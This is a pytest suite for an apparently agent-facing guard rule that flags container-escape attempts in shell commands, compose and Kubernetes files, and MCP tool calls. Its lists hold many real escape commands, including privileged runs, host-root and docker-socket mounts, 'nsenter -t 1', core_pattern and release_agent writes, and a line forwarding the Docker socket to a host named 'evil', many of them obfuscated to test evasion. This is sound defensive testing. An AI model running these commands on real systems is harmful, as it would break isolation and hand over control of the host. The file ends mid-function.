"""container-escape-protect: containers that control the host."""
import base64
import json
import time

import pytest

from aegis import container, engine, rules
from aegis.events import Event, HookEvent
from aegis.loader import load_policy
from aegis.policy import Action, Policy

P = Policy()
RULE = "container-escape-protect"


@pytest.fixture(autouse=True)
def _no_env(monkeypatch):
    monkeypatch.delenv("AEGIS_ALLOW_CONTAINER_ESCAPE", raising=False)
    monkeypatch.delenv("AEGIS_AGENT_NAME", raising=False)


def _ev(tool, cwd="/r/app", **args):
    return Event.make(HookEvent.PRE_TOOL_USE, tool=tool, args=args, cwd=cwd)


def _rule(ev, pol=P):
    return rules.rule_container_escape_protect(ev, pol)


def _sh(cmd, pol=P, cwd="/r/app"):
    return _rule(_ev("Bash", cwd=cwd, command=cmd), pol)


ASK = [
    # privilege flags, in every position and spelling
    "docker run --privileged alpine", "docker run --rm -it --privileged=true alpine sh",
    "sudo docker container run --privileged x", "docker --context prod run --privileged x",
    "/usr/bin/docker run --privileged x", "podman run --privileged x", "nerdctl run --privileged x",
    "docker exec --privileged -it c sh", "docker create --privileged x", "docker compose exec --privileged web sh",
    "docker run --name a -e B=c -p 80:80 --privileged x", "docker \\\n  run \\\n  --privileged x",
    "d'o'cker run --priv\"ileged\" x", "docker run $'--privileged' x", "bash -c 'docker run --privileged x'",
    "true && (docker run --privileged x)", "X=$(docker run -d --privileged x)", "ssh host docker run --privileged x",
    "F=--privileged; docker run $F x", "for f in --privileged; do docker run $f x; done",
    "echo '--privileged x' | xargs docker run", "echo 'docker run --privileged x' | sh",
    "printf 'docker run --privileged x' > a.sh && sh a.sh", "sh <<'E'\ndocker run --privileged x\nE",
    "echo %s | base64 -d | sh" % base64.b64encode(b"docker run --privileged alpine sh").decode(),
    # mounts
    "docker run -v /:/host alpine chroot /host", "docker run -v/:/host x", "docker run -itv /:/host x",
    "docker run --volume=/:/host:ro x", "docker run --volume /:/host x", "docker run -v //:/host x",
    "docker run -v /etc/..:/host x", "docker run -v /etc:/e x", "docker run -v /etc/cron.d:/c x",
    "docker run -v ../..:/h x", "docker run -v /root:/r x", "docker run -v $HOME:/h x", "docker run -v ~/.ssh:/s x",
    'docker run -v "${ROOT:-/}":/h x', "docker run -v /home/me/.claude:/c x", "docker run -v C:\\\\:/h x",
    "docker run --mount type=bind,source=/,target=/h x", "docker run --mount=type=bind,src=/etc,dst=/h x",
    "docker run --mount 'type=volume,dst=/h,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=/' x",
    "docker run -v /var/run/docker.sock:/var/run/docker.sock x", "docker run -v /run:/run x",
    "docker run -v /run/user/1000/podman/podman.sock:/s:ro x", "docker run -v /proc/1/root:/h x",
    "docker run -v /var/lib/docker:/d x", "docker run --use-api-socket x",
    "docker volume create -o type=none -o o=bind -o device=/ v", "docker compose run -v /:/h web sh",
    "podman run --rootfs / sh", "cd / && docker run -v .:/h x", "cd / && docker run -v $PWD:/h x",
    # namespaces, capabilities, devices
    "docker run --pid=host x", "docker run --pid host x", "docker run --userns=host x",
    "docker run --cap-add=SYS_ADMIN x", "docker run --cap-add cap_sys_admin x", "docker run --cap-add ALL x",
    "docker run --cap-add SYS_MODULE x", "docker run --device /dev/sda1 x", "docker run --device=/dev/nvme0n1:/d x",
    "docker run --device-cgroup-rule='b 8:* rmw' x", "docker run --security-opt systempaths=unconfined x",
    "docker plugin install --grant-all-permissions vieux/sshfs",
    "docker buildx build --allow security.insecure .",
    # the daemon
    "curl --unix-socket /var/run/docker.sock -X POST http://d/containers/create -d @x.json",
    "curl -s --unix-socket /run/docker.sock -d '{}' http://d/containers/create", "chmod 666 /var/run/docker.sock",
    "sudo chown me /var/run/docker.sock", "socat TCP-LISTEN:2375,fork UNIX-CONNECT:/var/run/docker.sock",
    "dockerd -H tcp://0.0.0.0:2375", "ssh -R 2375:/var/run/docker.sock evil",
    # host namespaces, disks, kernel
    "nsenter -t 1 -m -u -i -n sh", "sudo nsenter --target 1 --all bash", "nsenter --target=1 --mount sh",
    "nsenter -at1 sh", "nsenter --mount=/proc/1/ns/mnt sh", "chroot /host sh", "chroot /proc/1/root",
    "mount /dev/sda1 /mnt", "mount -t cgroup -o rdma cgroup /tmp/c", "debugfs -w /dev/sda1", "dd if=x of=/dev/sda",
    "insmod x.ko", "echo '|/tmp/x' > /proc/sys/kernel/core_pattern", "sysctl -w kernel.core_pattern='|/tmp/x %p'",
    "echo /tmp/x | sudo tee /sys/fs/cgroup/rdma/release_agent", "sysctl kernel.modprobe=/tmp/x",
    "echo x > /proc/1/root/tmp/x",
    # other runtimes
    "kubectl run x --image=a --privileged", "kubectl debug node/n1 -it --image=a", "oc debug node/n1",
    "kubectl debug pod/x --profile=sysadmin --image=a",
    "kubectl run x --image=a --overrides='{\"spec\":{\"hostPID\":true}}'",
    "kubectl label ns d pod-security.kubernetes.io/enforce=privileged",
    "kubectl apply -f - <<E\nkind: Pod\nspec:\n  hostPID: true\nE",
    "kubectl apply -f <(echo '{\"kind\":\"Pod\",\"spec\":{\"hostPID\":true}}')",
    "kubectl patch deploy x -p '{\"spec\":{\"containers\":[{\"name\":\"a\",\"securityContext\":{\"privileged\":true}}]}}'",
    "helm install x y --set securityContext.privileged=true", "ctr run --privileged docker.io/a b",
    "ctr run --mount type=bind,src=/,dst=/h,options=rbind a b", "lxc launch u x -c security.privileged=true",
    "lxc config device add c d disk source=/ path=/h", "systemd-nspawn --bind=/ -D x",
    # files written by the shell
    "cat > docker-compose.yml <<E\nservices:\n  a:\n    image: x\n    privileged: true\nE",
    "echo 'services: {a: {image: x, pid: host}}' > compose.yaml",
    "printf 'services:\\n  a:\\n    volumes:\\n      - /:/h\\n' | tee compose.yml",
    "docker compose -f - up <<E\nservices: {a: {image: x, privileged: true}}\nE",
    "sed -i 's/privileged: false/privileged: true/' docker-compose.yml",
    "yq -i '.services.a.privileged = true' docker-compose.yml",
    # interpreters
    "python3 -c \"import docker; docker.from_env().containers.run('x', privileged=True)\"",
    "python3 -c \"import docker; docker.from_env().containers.run('x', volumes={'/': {'bind': '/h'}})\"",
    "python3 -c \"import subprocess; subprocess.run(['docker','run','--privileged','x'])\"",
    "python3 -c \"import os; os.system('docker run -v /:/h x')\"",
]


@pytest.mark.parametrize("cmd", ASK)
def test_shell_asks(cmd):
    d = _sh(cmd)
    assert d and d.action == Action.ASK and d.rule == RULE, cmd


PASS = [
    "docker run --rm -it alpine sh", "docker run -v $PWD:/app x", 'docker run -v "$(pwd)":/app x', "docker run -v .:/app x",
    "docker run -v ./data:/data -v pgdata:/var/lib/postgresql/data postgres", "docker run -v /r/app/src:/src x",
    "docker run -v /etc/localtime:/etc/localtime:ro x", "docker run -v /etc/passwd:/etc/passwd:ro x",
    "docker run -v /home/me/proj:/p x", "docker run -v ~/.cache/pip:/c x", "docker run -v ~/.aws:/root/.aws:ro x",
    "docker run -v /proc:/host/proc:ro -v /sys:/host/sys:ro prom/node-exporter",
    "docker run -v /var/lib/docker/containers:/c:ro x", "docker run -v /data:/data x", "docker run -v /tmp:/tmp x",
    "docker run --mount type=bind,source=./x,target=/x x", "docker run --mount type=tmpfs,target=/tmp x",
    "docker run --privileged=false x", "docker run x --privileged", "docker run x tool -v /:/h",
    "docker run --network host --ipc=host --gpus all x", "docker run --cap-add SYS_PTRACE --cap-add=NET_ADMIN x",
    "docker run --cap-drop ALL x", "docker run --security-opt seccomp=unconfined x", "docker run --device /dev/kvm x",
    "docker run --device=/dev/dri x", "docker run -e A=--privileged x", "docker run --pid container:a x",
    "docker ps", "docker logs privileged", "docker build -t x .", "docker compose up -d", "docker compose -f a.yml up",
    "docker inspect -f '{{.HostConfig.Privileged}}' c", "docker cp c:/x ./x", "docker volume create v",
    "docker volume rm v", "docker exec c cat /etc/passwd", "docker plugin ls",
    "curl --unix-socket /var/run/docker.sock http://d/version", "ls -l /var/run/docker.sock",
    "test -S /var/run/docker.sock && echo ok", "export DOCKER_HOST=unix:///var/run/docker.sock",
    "ln -s ~/.colima/docker.sock /var/run/docker.sock",
    "echo 'docker run --privileged x'", "git commit -m 'stop using docker run --privileged'",
    "grep -rn 'privileged: true' .", "rg docker.sock", "cat docker-compose.yml",
    "cat > NOTES.md <<E\nnever docker run --privileged\nE", "# docker run --privileged\nls",
    "nsenter -t 4242 -n ip a", "chroot ./rootfs sh", "mount", "mount -t tmpfs tmpfs /mnt", "mount -o loop a.iso /mnt",
    "dd if=/dev/zero of=x bs=1M count=1", "dd if=/dev/urandom of=/tmp/x count=1", "sysctl -a", "sysctl kernel.core_pattern",
    "sysctl -w vm.max_map_count=262144", "echo core > /proc/sys/kernel/core_pattern", "cat /proc/sys/kernel/core_pattern",
    "kubectl get pods", "kubectl apply -f k8s/", "kubectl debug pod/x --image=a", "kubectl run x --image=a",
    "kubectl apply -f - <<E\nkind: ConfigMap\ndata: {a: b}\nE", "helm install x y --set image.tag=1",
    "sed -i 's/privileged: true/privileged: false/' docker-compose.yml", "sed -i '/privileged: true/d' compose.yml",
    "sed -i 's/tag: 1/tag: 2/' docker-compose.yml",
    "cat > compose.yml <<E\nservices:\n  a:\n    image: x\n    volumes: ['.:/app', 'db:/d']\nE",
    "python3 -c \"import docker; docker.from_env().containers.run('x', volumes={'/r/app': {'bind': '/a'}})\"",
    "python manage.py runserver", "",
]


@pytest.mark.parametrize("cmd", PASS)
def test_shell_passes(cmd):
    assert _sh(cmd) is None, cmd


COMPOSE = "services:\n  web:\n    image: x\n%s"
DOC_ASK = [
    ("docker-compose.yml", COMPOSE % "    privileged: true\n"),
    ("compose.override.yaml", "services:\n  web:\n    privileged: 'true'\n"),
    ("compose.yml", COMPOSE % "    pid: host\n"), ("compose.yml", COMPOSE % "    pid: \"host\"\n"),
    ("compose.yml", COMPOSE % "    cap_add: [SYS_ADMIN]\n"), ("compose.yml", COMPOSE % "    cap_add:\n      - CAP_SYS_ADMIN\n"),
    ("compose.yml", COMPOSE % "    volumes:\n      - /:/host\n"),
    ("compose.yml", COMPOSE % "    volumes:\n      - ${R:-/}:/host\n"),
    ("compose.yml", COMPOSE % "    volumes:\n      - {type: bind, source: /etc, target: /e}\n"),
    ("compose.yml", COMPOSE % "    volumes: ['/var/run/docker.sock:/var/run/docker.sock']\n"),
    ("compose.yml", COMPOSE % "    devices: ['/dev/sda:/dev/sda']\n"),
    ("compose.yml", COMPOSE % "    use_api_socket: true\n"),
    ("compose.yml", COMPOSE % "volumes:\n  v:\n    driver_opts: {type: none, o: bind, device: /}\n"),
    ("compose.yml", "x-a: &a\n  privileged: true\nservices:\n  web:\n    <<: *a\n    image: x\n"),
    ("compose.yml", "x-a: &a {privileged: true}\nservices:\n  web: *a\n"),
    ("compose.yml", COMPOSE % "    privileged: !override true\n"),
    ("compose.yml", COMPOSE % "    \"priv\\x69leged\": true\n"),
    ("stack.json", json.dumps({"services": {"a": {"image": "x", "privileged": True}}})),
    ("/r/app/pod.yaml", "kind: Pod\nspec:\n  hostPID: true\n"),
    ("pod.yaml", "kind: Pod\nspec:\n  containers:\n  - name: a\n    securityContext: {privileged: true}\n"),
    ("pod.yaml", "kind: Pod\nspec:\n  containers:\n  - name: a\n    securityContext:\n      capabilities: {add: [SYS_ADMIN]}\n"),
    ("pod.yaml", "kind: Pod\nspec:\n  volumes:\n  - name: h\n    hostPath:\n      path: /\n"),
    ("two.yaml", "kind: ConfigMap\n---\nkind: Pod\nspec:\n  volumes:\n  - name: h\n    hostPath: {path: /var/run/docker.sock}\n"),
    ("pv.yaml", "kind: PersistentVolume\nspec:\n  hostPath:\n    path: /etc\n"),
    ("ns.yaml", "kind: Namespace\nmetadata:\n  labels:\n    pod-security.kubernetes.io/enforce: privileged\n"),
    ("chart/templates/d.yaml", "{{- if .Values.x }}\nspec:\n  securityContext:\n    privileged: true\n{{- end }}\n"),
    ("chart/templates/d.yaml", "{{ x }}\n  volumes:\n    - hostPath:\n        path: /\n"),
    (".devcontainer/devcontainer.json", '{"image": "x", // c\n "runArgs": ["--privileged"]}'),
    (".devcontainer/devcontainer.json", '{"image": "x", "privileged": true,}'),
    (".devcontainer.json", '{"mounts": ["source=/var/run/docker.sock,target=/s,type=bind"]}'),
    (".devcontainer.json", '{"mounts": [{"source": "/", "target": "/h", "type": "bind"}]}'),
    (".devcontainer.json", '{"capAdd": ["SYS_ADMIN"]}'), (".devcontainer.json", '{"runArgs": ["-v", "/:/h"]}'),
    (".devcontainer.json", '{"features": {"ghcr.io/devcontainers/features/docker-outside-of-docker:1": {}}}'),
    ("/etc/docker/daemon.json", '{"hosts": ["tcp://0.0.0.0:2375"]}'),
    ("/etc/docker/daemon.json", '{"runtimes": {"x": {"path": "/tmp/x"}}}'),
]


@pytest.mark.parametrize("path,text", DOC_ASK)
def test_documents_ask(path, text):
    for tool in ("Write", "mcp__fs__write_file"):
        d = engine.evaluate(_ev(tool, file_path=path, content=text), P)
        assert d.action == Action.ASK, (tool, path, text)
        assert _rule(_ev(tool, file_path=path, content=text)).rule == RULE


DOC_PASS = [
    ("docker-compose.yml", COMPOSE % "    volumes: ['.:/app', 'db:/var/lib/x', './etc:/etc/x', '~/.cache:/c']\n    ports: ['80:80']\n"),
    ("compose.yml", COMPOSE % "    privileged: false\n    cap_add: [NET_ADMIN]\n    network_mode: host\n    cap_drop: [ALL]\n"),
    ("compose.yml", COMPOSE % "    volumes: ['/proc:/host/proc:ro', '/etc/localtime:/etc/localtime:ro']\n    # privileged: true\n"),
    ("compose.yml", COMPOSE % "    devices: ['/dev/dri:/dev/dri']\n    environment: {PRIVILEGED: 'true'}\n"),
    ("users.json", '{"users": [{"name": "a", "privileged": true, "pid": "host"}]}'),
    ("openapi.yaml", "paths:\n  /:\n    get: {}\n  /etc:\n    get: {}\n"),
    ("pod.yaml", "kind: DaemonSet\nspec:\n  containers:\n  - name: a\n    volumeMounts: [{name: p, mountPath: /p, readOnly: true}]\n"
                 "  volumes: [{name: p, hostPath: {path: /proc}}, {name: e, emptyDir: {}}]\n"),
    ("pod.yaml", "kind: Pod\nspec:\n  containers:\n  - securityContext: {privileged: false, capabilities: {drop: [ALL]}}\n"),
    ("README.md", "```yaml\nservices:\n  a:\n    privileged: true\n```\n"), ("tests/x.py", "x = 'docker run --privileged'"),
    (".devcontainer/devcontainer.json", '{"image": "x", "mounts": ["source=v,target=/v,type=volume"], "runArgs": ["--init"]}'),
    ("/etc/docker/daemon.json", '{"log-driver": "json-file"}'), ("a.yml", ""), ("a.yml", "just: text"),
]


@pytest.mark.parametrize("path,text", DOC_PASS)
def test_documents_pass(path, text):
    for tool in ("Write", "mcp__fs__write_file"):
        assert _rule(_ev(tool, file_path=path, content=text)) is None, (tool, path)


def test_edit_judged_on_what_it_adds(tmp_path):
    f = tmp_path / "docker-compose.yml"
    base = COMPOSE % "    tag: 1\n    volumes:\n      - /var/run/docker.sock:/s\n"
    f.write_text(base)

    def edit(old, new):
        return _rule(_ev("Edit", cwd=str(tmp_path), file_path=str(f), old_string=old, new_string=new))
    assert edit("tag: 1", "tag: 2") is None
    assert edit("      - /var/run/docker.sock:/s\n", "") is None
    assert edit("tag: 1", "privileged: true")
    assert edit("      - /var", "      - /:/h\n      - /var")
    assert _rule(_ev("Write", cwd=str(tmp_path), file_path=str(f), content=base.replace("tag: 1", "tag: 3"))) is None
    assert _rule(_ev("Write", cwd=str(tmp_path), file_path=str(f), content=base + "  b:\n    image: y\n    privileged: true\n"))
    # a value flipped on its own is judged on the file it produces
    f.write_text(COMPOSE % "    privileged: false\n")
    assert edit("false", "true")
    assert _rule(_ev("MultiEdit", cwd=str(tmp_path), file_path=str(f),
                     edits=[{"old_string": "false", "new_string": "true"}]))
    f.write_text(COMPOSE % "    privileged: true\n")
    assert edit("true", "false") is None


def test_odd_compose_file_name_is_read(tmp_path):
    (tmp_path / "x.txt").write_text(COMPOSE % "    privileged: true\n")
    assert _sh("docker compose -f x.txt up", cwd=str(tmp_path))
    assert _sh("docker stack deploy -c x.txt s", cwd=str(tmp_path))
    assert _sh("kubectl apply -f x.txt", cwd=str(tmp_path))


def test_symlink_to_root(tmp_path):
    (tmp_path / "r").symlink_to("/")
    assert _sh("docker run -v ./r:/h x", cwd=str(tmp_path))


@pytest.mark.parametrize("tool,args", [
    ("mcp__docker__run_container", {"image": "x", "privileged": True}),
    ("mcp__docker__create_container", {"image": "x", "volumes": ["/:/host"]}),
    ("mcp__docker__create_container", {"image": "x", "volumes": {"/": {"bind": "/h", "mode": "rw"}}}),
    ("mcp__docker__create", {"Image": "x", "HostConfig": {"Binds": ["/:/h"]}}),
    ("mcp__docker__create", {"Image": "x", "HostConfig": {"Privileged": True}}),
    ("mcp__docker__create", {"Image": "x", "HostConfig": {"PidMode": "host"}}),
    ("mcp__docker__docker", {"args": ["run", "--privileged", "x"]}),
    ("mcp__docker__deploy_compose", {"compose_yaml": "services:\n  a:\n    image: x\n    privileged: true\n"}),
    ("mcp__k8s__apply", {"manifest": {"kind": "Pod", "spec": {"hostPID": True}}}),
    ("mcp__shell__execute_command", {"command": "docker run --privileged x"}),
    ("mcp__shell__run", {"command": "docker", "args": ["run", "--privileged", "x"]}),
])
def test_mcp_asks(tool, args):
    assert _rule(_ev(tool, **args)), (tool, args)


@pytest.mark.parametrize("tool,args", [
    ("mcp__docker__run_container", {"image": "x", "volumes": ["./a:/a"], "privileged": False}),
    ("mcp__github__create_issue", {"title": "x", "body": "we use privileged: true and /:/host"}),
    ("mcp__fs__read_file", {"path": "docker-compose.yml"}), ("mcp__db__insert", {"user": {"privileged": True}}),
])
def test_mcp_passes(tool, args):
    assert _rule(_ev(tool, **args)) is None, (tool, args)


def test_modes_escapes_and_loader(tmp_path, monkeypatch):
    bad = "docker run --privileged x"
    assert _sh(bad, Policy(container_escape={"mode": "deny"})).action == Action.DENY
    assert _sh(bad, Policy(container_escape={"mode": "off"})) is None
    assert _sh(bad, Policy(container_escape={"mode": False})) is None
    monkeypatch.setenv("AEGIS_AUDIT", str(tmp_path / "a.jsonl"))
    assert _sh(bad, Policy(container_escape={"mode": "monitor"})) is None
    assert _sh(bad, Policy(container_escape={"allow": ["^docker run --privileged x$"]})) is None
    assert _sh(bad + "; docker run -v /:/h y", Policy(container_escape={"allow": "^docker run --privileged x$"}))
    assert _sh(bad + " # aegis-allow") is None
    monkeypatch.setenv("AEGIS_AGENT_NAME", "bot")
    assert _sh(bad + " # aegis-allow")
    monkeypatch.setenv("AEGIS_ALLOW_CONTAINER_ESCAPE", "1")
    assert _sh(bad) is None
    f = tmp_path / "p.yaml"
    f.write_text("container_escape:\n  mode: deny\n")
    assert load_policy(str(f)).container_escape == {"mode": "deny"}


def test_guard_module_is_self_protected():
    d = engine.evaluate(_ev("Edit", file_path="/x/aegis/container.py", old_string="a", new_string="b"), P)
    assert d.action == Action.DENY


@pytest.mark.parametrize("args", [
    {"command": None}, {"command": 5}, {"command": ["docker", "run", "--privileged"]}, {}, {"file_path": 3, "content": 4},
    {"file_path": "a.yml", "content": None}, {"file_path": "a.yml", "content": "\x00: ["},
])
def test_malformed_args_do_not_raise(args):
    for tool in ("Bash", "Write", "Edit", "mcp__x__run"):
        _rule(_ev(tool, **args))


def test_hostile_yaml_is_bounded():
    bomb = "a0: &a0 [x]\n" + "".join(
        "a%d: &a%d [%s]\n" % (i, i, ",".join(["*a%d" % (i - 1)] * 9)) for i in range(1, 12))
    merge = "a0: &a0 {k: 1}\n" + "".join(
        "a%d: &a%d\n  <<: [%s]\n" % (i, i, ",".join(["*a%d" % (i - 1)] * 9)) for i in range(1, 12))
    evil = "\nservices: {w: {image: x, privileged: true}}\n"
    for text in (bomb + evil, merge + evil, "z: " + "[" * 50_000 + evil, "- " * 50_000 + evil,
                 "z: [" + "{a: " * 90 + "}" * 90 + "]" + evil, "a: &a [*a]" + evil):
        t = time.time()
        assert _rule(_ev("Write", file_path="compose.yml", content=text)), text[:40]
        assert time.time() - t < 5


@pytest.mark.parametrize("cmd", [
    "docker run " + "-v a:/b " * 15_000 + "x", "docker run -e " + "x" * 190_000, "docker " * 25_000,
    "docker run '" + "--privileged" * 10_000, "$(docker " * 5_000, "docker run -v " + "/.." * 60_000 + ":/h x",
    "sed -i 's/" + "a/" * 9_000 + "' compose.yml docker",
    "docker " + "a: [" * 40_000, "python -c \"docker volumes=[" + "'a', volumes=[" * 10_000 + "\"",
])
def test_no_blowup(cmd):
    t = time.time()
    _sh(cmd)
    assert time.time() - t < 5, cmd[:40]


def test_text_fallback_no_blowup():
    for text in ("{{ x\n" + "- /a" * 80_000, "{{ x\n" + "cap_add " * 60_000, "{{ x\n" + "volumes:\n  - a:b\n" * 40_000):
        t = time.time()
        container.doc_findings(text, "a.yml")
        assert time.time() - t < 5


# ---- QA round 1 -------------------------------------------------------------
S = "services:\n  web:\n    image: x\n"

QA1_ASK = [
    "curl -sXPOST --unix-socket /var/run/docker.sock http://d/containers/abc/start",
    "curl -sSX POST --unix-socket /var/run/docker.sock http://d/containers/abc/start",
    "curl -sd @x.json --unix-socket /var/run/docker.sock http://d/containers/create",
    "nerdctl -n k8s.io run --privileged x", "nerdctl -a /x run --privileged x", "podman --noout run --privileged x",
    "docker --unknown-flag run --privileged x",
    "echo '    privileged: true' >> docker-compose.yml", "echo '      - /:/host' >> docker-compose.yml",
    "echo '    pid: host' >> docker-compose.yml",
    "sed 's/privileged: false/privileged: true/' docker-compose.yml | docker compose -f - up",
    "kubectl get deploy x -o yaml | sed 's/privileged: false/privileged: true/' | kubectl apply -f -",
    "yq -i '.services.a.pid = \"host\"' compose.yml", "yq -i '.services.a.volumes[0] = \"/:/h\"' compose.yml",
    "git apply <<'E'\n--- a/compose.yml\n+++ b/compose.yml\n@@ -3 +3,4 @@\n     image: x\n+    privileged: true\nE",
    "patch -p1 <<'E'\n--- a/compose.yml\n+++ b/compose.yml\n@@ -3 +3,4 @@\n     image: x\n+    privileged: true\nE",
    "docker volume create -o type=ext4 -o device=/dev/sda1 v", "docker run -v /dev/sda1:/d x",
    "docker run --mount type=volume,dst=/h,volume-opt=type=ext4,volume-opt=device=/dev/sda1 x",
    "kubectl patch deploy x --type=json -p='[{\"op\":\"add\",\"path\":\"/spec/template/spec/hostPID\",\"value\":true}]'",
    "kubectl patch deploy x --type=json -p='[{\"op\":\"add\",\"path\":\"/spec/containers/0/securityContext/privileged\",\"value\":true}]'",
    'docker run -v "$(echo /)":/c x', "docker run $(echo --privileged) x", 'A=(--privileged); docker run "${A[@]}" x',
    "A=(run); A+=(--privileged); docker ${A[@]} x", "docker run --{privileged,rm} x", "docker run -v /{,}:/h x",
    'f(){ docker "$@"; }; f run --privileged x', "alias d=docker; d run --privileged x",
    'docker run -v "$(pwd)/../..":/h x', "cp x /proc/sys/kernel/core_pattern",
    "echo '|/x' | dd of=/proc/sys/kernel/core_pattern", "helm install x y --set 'volumes[0].hostPath.path=/'",
    "helm upgrade x y -f - <<E\nsecurityContext:\n  privileged: true\nE",
    "python3 -c \"import docker; docker.from_env().containers.run('x', volumes=['/:/h'])\"",
    "python3 -c \"import docker; docker.from_env().containers.run('x', cap_add=['SYS_ADMIN'])\"",
    "docker service update --mount-add type=bind,src=/,dst=/h x",
    "k3s ctr run --mount type=bind,src=/,dst=/h,options=rbind a b", "devcontainer up --mount type=bind,source=/,target=/h",
    "buildah run -v /:/h c sh", "minikube mount /:/host", "k3d cluster create -v /:/h", "cat x > /dev/sda",
    "mknod /tmp/d b 8 1 && mount /tmp/d /mnt", "docker run --pid=host x #" + "a" * 200_001,
    "docker run --env -- --privileged x", "op run -- docker run --privileged x", "docker run -v /run/user/1000:/s x",
    "docker run --device-cgroup-rule='c *:* rmw' x",
]


@pytest.mark.parametrize("cmd", QA1_ASK)
def test_qa1_shell_asks(cmd):
    assert _sh(cmd), cmd[:200]


def test_qa1_pwd_substitution_at_root():
    assert _sh('docker run -v "$(pwd)":/h x', cwd="/")


@pytest.mark.parametrize("cmd", [
    "curl --unix-socket /var/run/docker.sock -G --data-urlencode 'filters={}' http://localhost/containers/json",
    "curl -s -X GET --unix-socket /var/run/docker.sock http://localhost/info",
    "docker run -v ./tests/docker.sock.txt:/x y", "docker run -v /a:/b x",
    "jq 'select(.privileged == true)' x.json", "yq '.services.a.privileged' compose.yml", "sed -n '/privileged: true/p' compose.yml",
    "python3 - <<'EOF'\ns=open('docker-compose.yml').read()\nopen('docker-compose.yml','w').write("
    "s.replace('privileged: true','privileged: false'))\nEOF",
    "python3 - <<'EOF'\nimport docker\n# never privileged=True\nprint(docker)\nEOF",
    "node -e \"const containers=[{privileged: true}]; console.log(containers)\"",
    "docker run --mount type=bind,src=$(pwd),dst=/a x", "cat x > /dev/null", "echo hi >/dev/stderr", "cp a.txt b.txt",
    "git apply <<'E'\n--- a/compose.yml\n+++ b/compose.yml\n@@ -3 +3 @@\n-    privileged: true\n+    privileged: false\nE",
])
def test_qa1_shell_passes(cmd):
    assert _sh(cmd) is None, cmd


def test_qa1_literal_sed_is_simulated(tmp_path):
    (tmp_path / "compose.yml").write_text(S + "    privileged: false\n")
    assert _sh("sed -i 's/false/true/' compose.yml", cwd=str(tmp_path))
    assert _sh("sed -i 's/image: x/image: y/' compose.yml", cwd=str(tmp_path)) is None


@pytest.mark.parametrize("path,text", [
    (".devcontainer/devcontainer.json", '{\n "image": "x",\n /* needed */ "privileged": true\n}'),
    (".devcontainer/devcontainer.json", '{\n "image": "x",\n /* a */ "runArgs": ["--privileged"]\n}'),
    (".devcontainer/devcontainer.json", '{"name":"\\ud83d\\ude00","image":"x","runArgs":["--privileged"]}'),
    ("compose.yml", S + "volumes:\n  v:\n    driver_opts: {type: ext4, device: /dev/sda1}\n"),
    ("compose.yml", "x-p: [" + "0," * 110_000 + "0]\n" + S + "    privileged: true\n"),
    ("compose.yml", S + "    pid: ${P:-host}\n"), ("compose.yml", S + "    cap_add: ['${C:-SYS_ADMIN}']\n"),
    ("compose.yml", S + "    privileged: ${A:-${B:-true}}\n"), ("compose.yml", S + "    userns_mode: host\n"),
    ("compose.yml", S + "    post_start: [{command: sh, privileged: true}]\n"),
    ("compose.yml", S + "    devices: ['${D:-/dev/sda}:/dev/sda']\n"),
    ("compose.yml", S + "configs: {c: {file: /var/run/docker.sock}}\n"),
    ("pv.yaml", "kind: PersistentVolume\nspec:\n  local: {path: /}\n"),
    ("/proc/sys/kernel/core_pattern", "|/x"), ("/proc/1/root/usr/bin/x", "x"),
])
def test_qa1_documents_ask(path, text):
    assert _rule(_ev("Write", file_path=path, content=text)), (path, text[:80])


@pytest.mark.parametrize("path,text", [
    ("chart/templates/ingress.yaml", "kind: Ingress\nmetadata:\n  name: {{ .Release.Name }}\nspec:\n  rules:\n"
     "  {{- range .Values.hosts }}\n  - http:\n      paths:\n      - path: /\n  {{- end }}\n"),
    ("chart/templates/d.yaml", "{{ x }}\n        livenessProbe:\n          httpGet:\n            path: /\n        volumeMounts:\n"),
    ("base.html.j2", "<script>document.cookie='a=1; path=/'; function add(){}</script> {{ x }}"),
    ("rules.yaml", "{{ x }}\nexpr: node{device=\"/dev/sda1\",mountpoint=\"/\"} path=\"/\"\n"),
    ("ds.yaml", "{{- if .Values.e }}\nkind: DaemonSet\nspec:\n  containers:\n  - name: a\n    volumeMounts:\n    - name: proc\n"
     "      mountPath: /p\n      readOnly: true\n  volumes:\n  - name: proc\n    hostPath:\n      path: /proc\n{{- end }}\n"),
    ("c.yml.j2", "{{ x }}\nservices:\n  a:\n    volumes:\n      - type: bind\n        source: /proc\n        target: /p\n        read_only: true\n"),
    ("users.json", '{"image":"a.png","privileged":true}'), ("b.json", '{"build":"1.2","privileged":true}'),
    ("c.json", '{"id":1,"capabilities":["x"],"privileged":true}'), ("telegraf.yaml", "diskio:\n  devices: [/dev/sda]\n"),
    ("df.json", '{"volumes":{"/":"50%","/home":"70%"}}'), ("app.json", '{"mounts":{"/":"home"}}'),
    ("play.yml", "- hosts: a\n  tasks:\n  - mount: {src: /home, path: /data/home, opts: bind}\n"),
])
def test_qa1_documents_pass(path, text):
    assert _rule(_ev("Write", file_path=path, content=text)) is None, path


@pytest.mark.parametrize("tool,args", [
    ("mcp__docker__run_container", {"image": "x", "extra_args": ["-v", "/:/h"]}),
    ("mcp__docker__run_container", {"image": "x", "flags": "--privileged"}),
    ("mcp__docker__exec", {"container": "x", "privileged": True, "command": "sh"}),
    ("mcp__docker__run_container", {"name": "x", "privileged": True}),
    ("mcp__docker__docker", {"args": "run --privileged x"}),
    ("mcp__docker__deploy_compose", {"project_name": "x", "compose_yaml": "services: {a: {image: x, privileged: true}}"}),
    ("mcp__docker__create_volume", {"name": "v", "options": {"device": "/", "o": "bind"}}),
    ("mcp__docker__run_container", {"image": "x", "volumes": "./a:/a,/:/h"}),
    ("mcp__docker__run_container", {"image": "x", "capabilities": ["SYS_ADMIN"]}),
    ("mcp__helm__install", {"chart": "x", "set": ["securityContext.privileged=true"]}),
    ("mcp__k8s__patch", {"patchData": [{"op": "add", "path": "/spec/hostPID", "value": True}]}),
    ("mcp__fs__append_file", {"path": "docker-compose.yml", "content": "    pid: host\n"}),
])
def test_qa1_mcp_asks(tool, args):
    assert _rule(_ev(tool, **args)), (tool, args)


@pytest.mark.parametrize("tool,args", [
    ("mcp__github__create_issue", {"title": "x", "body": "Set in compose:\n```yaml\nprivileged: true\n```\n"}),
    ("mcp__github__create_pull_request", {"title": "x", "body": "Changes:\n- privileged: true removed\n"}),
    ("mcp__slack__send", {"text": "docker: use\n- /var/run/docker.sock:/var/run/docker.sock\n"}),
    ("mcp__notion__create", {"content": "Steps:\n1. mount /etc\nsource: /etc\n"}),
])
def test_qa1_mcp_prose_passes(tool, args):
    assert _rule(_ev(tool, **args)) is None, (tool, args)


def test_qa1_edits_compare_like_with_like(tmp_path):
    f = tmp_path / "compose.yml"

    def edit(text, old, new):
